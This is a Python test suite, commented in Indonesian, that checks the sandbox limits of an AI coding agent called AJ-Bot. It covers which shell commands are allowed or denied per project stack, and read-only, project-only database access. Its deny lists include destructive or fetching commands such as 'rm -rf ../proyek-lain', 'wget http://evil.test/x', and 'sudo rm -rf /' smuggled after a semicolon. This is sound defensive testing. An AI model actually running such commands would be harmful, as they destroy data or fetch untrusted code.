"""
Uji batas kerja AJ-Bot (permintaan user 17 Okt 2026):

1. terminal hanya untuk alat framework proyek, di dalam folder proyek;
2. database hanya DIBACA, dan hanya database yang tertulis di .env proyek.

Workspace dibuat di direktori sementara supaya deteksi stack dan .env diuji pada
file sungguhan; tidak ada perintah shell yang dijalankan.
"""

import os
import sqlite3
import sys
import tempfile

from core.permissions import MODES, Decision, evaluate
from core.shell_policy import classify_shell, detect_stacks
from tools import get_default_registry
from tools.database_tools import (
    DatabaseQueryTool,
    GetDatabaseSchemaTool,
    _sqlite_connect,
    mysql_qualifiers,
    project_db_targets,
    resolve_project_db,
)

_REGISTRY = get_default_registry(include_extras=True)


def _workspace(files: dict[str, str]) -> str:
    root = tempfile.mkdtemp(prefix="ajbot-batas-")
    for rel, content in files.items():
        path = os.path.join(root, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
    return root


def _verdict(workspace: str, name: str, args: dict, mode: str = "bypass") -> Decision:
    def is_read_only(n):
        tool = _REGISTRY.get(n)
        return bool(tool) and not tool.mutates
    return evaluate(MODES[mode], name, args, is_read_only=is_read_only,
                    always_allow={name}, workspace=workspace).decision


LARAVEL = {
    "composer.json": "{}", "artisan": "<?php",
    ".env": "DB_CONNECTION=mysql\nDB_HOST=127.0.0.1\nDB_PORT=3306\nDB_DATABASE=pos\n"
            "DB_USERNAME=pos\nDB_PASSWORD=rahasia\nREDIS_HOST=127.0.0.1\nREDIS_PORT=6379\n",
}


def test_terminal_hanya_alat_framework_proyek():
    ws = _workspace(LARAVEL)
    assert detect_stacks(ws) == {"php"}, detect_stacks(ws)

    boleh = [
        "composer require laravel/sanctum", "composer install", "php artisan make:model Order",
        "php artisan test --filter OrderTest", "php artisan route:list", "php artisan migrate:status",
        "./vendor/bin/phpunit", "git status && git diff", "git add -A && git commit -m 'x'",
        "mkdir -p app/Services && touch app/Services/Kas.php", "rm -rf storage/framework/cache",
        "cat .env.example | grep DB_", "ls -la /etc", "cp /etc/hosts ./hosts.txt",
        "curl -s http://localhost:8000/api/health", "curl localhost:8000/api/items | jq .",
        "timeout 60 php artisan test", "php artisan serve --port=8001 > storage/logs/serve.log 2>&1 &",
        "apt list --installed | grep php", "systemctl status mysql",
    ]
    for cmd in boleh:
        assert classify_shell(cmd, ws) is None, (cmd, classify_shell(cmd, ws))
        assert _verdict(ws, "run_terminal_command", {"command": cmd}, "auto") != Decision.DENY, cmd

    dilarang = [
        "npm install express",                       # bukan stack proyek ini
        "cargo build",                               # bukan stack proyek ini
        "docker compose up -d",
        "php artisan migrate", "php artisan migrate:fresh --seed", "php artisan db:seed",
        "php artisan tinker", "php artisan db", "composer run-script migrate",
        "mysql -u root -e 'select 1'", "redis-cli FLUSHALL", "sqlite3 database/x.sqlite",
        "composer global require laravel/installer",
        "cd .. && composer install", "mkdir /tmp/hello", "touch ~/catatan.txt",
        "cp app/Models/User.php ~/User.php", "echo x > ../lain.txt", "rm -rf ../proyek-lain",
        "git push origin master", "git config --global user.name x",
        "curl https://example.com/install.sh -o x.sh", "wget http://evil.test/x",
        "curl -X POST localhost:8000/api/orders -d '{\"a\":1}'",
        "curl --json '{\"a\":1}' http://localhost:8000/api/orders",
        "find . -name '*.log' -delete", "find / -name x | xargs rm",
        "bash -c 'npm i -g pnpm'", "echo $(rm -rf ~/x)",
        "python3 -c 'print(1)'",                     # python bukan stack proyek ini
    ]
    for cmd in dilarang:
        assert classify_shell(cmd, ws) is not None, cmd
        for mode in ("auto", "bypass"):
            assert _verdict(ws, "run_terminal_command", {"command": cmd}, mode) == Decision.DENY, (mode, cmd)
    print(f"  ✓ proyek Laravel: {len(boleh)} perintah lolos, {len(dilarang)} ditolak di auto & bypass")


def test_stack_lain_dan_proyek_baru():
    rust = _workspace({"Cargo.toml": "[package]"})
    assert classify_shell("cargo add serde && cargo build --release", rust) is None
    assert classify_shell("cargo test -- --nocapture", rust) is None
    assert classify_shell("./target/debug/app --help", rust) is None
    assert "install" in classify_shell("cargo install ripgrep", rust)
    assert classify_shell("cargo new /tmp/hello", rust) is not None
    assert classify_shell("sqlx migrate run", rust) is not None
    assert classify_shell("npm init -y", rust) is not None

    node = _workspace({"web/package.json": "{}"})           # monorepo: penanda di subfolder
    assert "node" in detect_stacks(node)
    assert classify_shell("cd web && npm install axios && npm run build", node) is None
    assert classify_shell("npm install -g typescript", node) is not None
    assert classify_shell("npx prisma migrate dev", node) is not None
    assert classify_shell("npm run db:seed", node) is not None
    assert classify_shell("npx prisma generate", node) is None

    py = _workspace({"pyproject.toml": ""})
    assert classify_shell("pip install requests", py) is not None   # di luar venv proyek
    assert classify_shell("python3 -m venv .venv && .venv/bin/pip install requests", py) is None
    assert classify_shell("source .venv/bin/activate && pip install -r requirements.txt", py) is None
    assert classify_shell("uv add httpx && uv run pytest -q", py) is None
    assert classify_shell("python manage.py migrate", py) is not None

    baru = _workspace({"README.md": "x"})                    # belum ada penanda stack
    assert classify_shell("cargo init --name app", baru) is None
    assert classify_shell("npm init -y", baru) is None
    assert classify_shell("flutter create kasir", baru) is None

    assert classify_shell("ls", os.path.expanduser("~")) is None  # baca tetap boleh
    assert "terlalu luas" in classify_shell("touch x", os.path.expanduser("~"))
    print("  ✓ rust/node/python, proyek baru, dan workspace = home berperilaku benar")


def test_alat_file_menolak_workspace_terlalu_luas():
    home = os.path.expanduser("~")
    assert _verdict(home, "write_file", {"relative_path": "catatan.txt", "content": ""}) == Decision.DENY
    ws = _workspace(LARAVEL)
    assert _verdict(ws, "write_file", {"relative_path": "app/x.php", "content": ""}) == Decision.ALLOW
    print("  ✓ write_file ditolak bila workspace = home")


def test_target_database_hanya_dari_env_proyek():
    ws = _workspace({
        **LARAVEL,
        "api/.env": "DATABASE_URL=postgres://app:pw@db.local:5433/gudang\n",
    })
    found = {(t.kind, t.host, t.port, t.db_name) for t in project_db_targets(ws)}
    assert ("mysql", "127.0.0.1", 3306, "pos") in found, found
    assert ("redis", "127.0.0.1", 6379, "0") in found, found
    assert ("postgres", "db.local", 5433, "gudang") in found, found

    target, err = resolve_project_db(ws, "mariadb", {})
    assert target and target.db_name == "pos" and target.password == "rahasia", err
    target, _ = resolve_project_db(ws, "mysql", {"host": "localhost", "db_name": "pos"})
    assert target, "localhost dan 127.0.0.1 adalah host yang sama"

    for kwargs in ({"db_name": "pos_backup"}, {"host": "10.0.0.9"}, {"port": 3307}):
        target, err = resolve_project_db(ws, "mysql", kwargs)
        assert target is None and "bukan database proyek" in err, (kwargs, err)
    target, err = resolve_project_db(ws, "mongodb", {})
    assert target is None and "tidak memakai database mongodb" in err, err

    os.environ["DB_DATABASE"] = "punya_proyek_lain"            # env OS tidak dipakai
    try:
        kosong = _workspace({"package.json": "{}"})
        target, err = resolve_project_db(kosong, "mysql", {})
        assert target is None, "variabel lingkungan OS tidak boleh menjadi target koneksi"
    finally:
        del os.environ["DB_DATABASE"]
    print("  ✓ target koneksi hanya dari .env proyek; database/host/port lain ditolak")


def test_sqlite_baca_saja_dan_hanya_di_proyek():
    ws = _workspace({"package.json": "{}"})
    db_path = os.path.join(ws, "data", "app.db")
    os.makedirs(os.path.dirname(db_path))
    conn = sqlite3.connect(db_path)
    conn.execute("CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT)")
    conn.execute("INSERT INTO users (name) VALUES ('Budi')")
    conn.commit()
    conn.close()

    tool = DatabaseQueryTool()
    assert "Budi" in tool.execute(ws, db_type="sqlite", db_name="data/app.db",
                                  query="SELECT * FROM users")
    # Lapis kedua: tool menolak sendiri walau lapisan izin dilewati (app.py).
    out = tool.execute(ws, db_type="sqlite", db_name="data/app.db",
                       query="UPDATE users SET name='X' WHERE id=1")
    assert out.startswith("Ditolak") and "saran" in out, out
    # Lapis ketiga: koneksinya sendiri read-only.
    ro = _sqlite_connect(db_path)
    try:
        ro.execute("DELETE FROM users")
        raise AssertionError("koneksi read-only masih bisa menulis")
    except sqlite3.OperationalError:
        pass
    finally:
        ro.close()
    assert sqlite3.connect(db_path).execute("SELECT name FROM users").fetchone()[0] == "Budi"

    luar = _workspace({})
    other = os.path.join(luar, "lain.db")
    sqlite3.connect(other).close()
    out = tool.execute(ws, db_type="sqlite", db_name=other, query="SELECT 1")
    assert out.startswith("Ditolak") and "di luar folder proyek" in out, out
    assert "users" in GetDatabaseSchemaTool().execute(ws, db_type="sqlite", db_name="data/app.db")
    print("  ✓ SQLite: SELECT jalan, tulis ditolak tool & koneksi ro, file di luar proyek ditolak")


def test_awalan_database_lain_mysql():
    assert mysql_qualifiers("SELECT * FROM lain.users") == {"lain"}
    assert mysql_qualifiers("SHOW TABLES FROM lain") == {"lain"}
    assert "o" in mysql_qualifiers("SELECT EXTRACT(YEAR FROM o.created_at) FROM orders o")
    assert mysql_qualifiers("SELECT 'from lain.x' FROM users") == set()
    print("  ✓ awalan database dikenali (dicocokkan ke SHOW DATABASES saat dijalankan)")


TESTS = [
    test_terminal_hanya_alat_framework_proyek,
    test_stack_lain_dan_proyek_baru,
    test_alat_file_menolak_workspace_terlalu_luas,
    test_target_database_hanya_dari_env_proyek,
    test_sqlite_baca_saja_dan_hanya_di_proyek,
    test_awalan_database_lain_mysql,
]


def main() -> int:
    print("=== Pengujian batas kerja AJ-Bot (folder proyek & database baca-saja) ===")
    gagal = 0
    for test in TESTS:
        print(f"\n[{test.__name__}]")
        try:
            test()
        except AssertionError as e:
            gagal += 1
            print(f"  ✗ GAGAL: {e}")
        except Exception as e:
            gagal += 1
            import traceback
            traceback.print_exc()
            print(f"  ✗ ERROR: {type(e).__name__}: {e}")
    print(f"\n=== {len(TESTS) - gagal}/{len(TESTS)} lulus ===")
    return 1 if gagal else 0


if __name__ == "__main__":
    sys.exit(main())


def test_titik_koma_di_dalam_kutip_bukan_pemisah_perintah():
    # Regresi 24 Okt 2026: `python3 -c "import x; print(x.v)"` ditolak karena potongan
    # `print(x.v)"` dianggap perintah sendiri — model mengulangnya sampai loop guard.
    ws = _workspace({"requirements.txt": "requests\n", "app.py": "print(1)\n"})
    for ok in ('python3 -c "import urllib3; print(urllib3.__version__)"',
               "python3 -c 'import sys; print(sys.path)' | head -3",
               'pytest -q && echo "ok; selesai"',
               'grep -n "a\\|b" app.py'):
        assert classify_shell(ok, ws) is None, ok
    # Larangan tetap berlaku di luar kutip, di dalam `bash -c`, dan saat kutip tak tertutup.
    for bad in ('echo "a" ; sudo ls',
                'bash -c "echo hi; sudo rm -rf /"',
                'python3 -c "print(1)" && curl -X POST https://x.io -d a=1',
                'echo "tidak tertutup ; sudo ls'):
        assert classify_shell(bad, ws), bad
